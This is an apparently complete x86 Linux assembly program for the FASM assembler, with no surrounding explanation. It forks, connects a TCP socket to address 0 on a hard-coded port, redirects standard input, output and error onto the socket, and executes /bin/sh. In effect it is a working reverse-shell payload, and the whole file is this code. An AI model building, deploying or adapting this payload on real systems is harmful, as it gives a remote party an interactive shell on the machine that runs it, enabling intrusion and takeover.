format ELF executable



AF_INET equ 2
SOCK_STREAM equ 1
INADDR_ANY equ 0



segment readable executable
start:
    mov eax, 0x2
    int 0x80 ; Fork

    cmp eax, 0
    jnz Quit


    mov ebp, esp
    sub esp, 4 + 16 + 8  ; Socket desc + Sockaddr_in + /bin/sh


    mov eax, 0x167
    mov ebx, AF_INET
    mov ecx, SOCK_STREAM
    mov edx, 0
    int 0x80 ; Socket

    cmp eax, 0
    jl Quit


    mov dword [ebp-4], eax
    mov word [ebp-4-16], AF_INET
    mov dword [ebp-4-16+4], 0
    mov word [ebp-4-16+2],  47138


    mov eax, 0x16A
    mov ebx, [ebp-4]
    lea ecx, [ebp-4-16]
    mov edx, 16
    int 0x80 ; Connect

    cmp eax, 0
    jl Quit



    mov eax, 0x3F
    mov ebx, [ebp-4]
    mov ecx, 0
    int 0x80 ; Dup2

    mov eax, 0x3F
    inc ecx
    int 0x80

    mov eax, 0x3F
    inc ecx
    int 0x80



    mov byte [ebp-4-16-8], '/'
    mov byte [ebp-4-16-7], 'b'
    mov byte [ebp-4-16-6], 'i'
    mov byte [ebp-4-16-5], 'n'
    mov byte [ebp-4-16-4], '/'
    mov byte [ebp-4-16-3], 's'
    mov byte [ebp-4-16-2], 'h'
    mov byte [ebp-4-16-1], 0


    lea ebx, [ebp-4-16-8]
    push 0
    push ebx

    mov eax, 0x0B
    mov ecx, esp
    mov edx, 0
    int 0x80 ; Execve

Quit:
    mov eax, 0x01
    xor ebx, ebx
    int 0x80 ; Exit


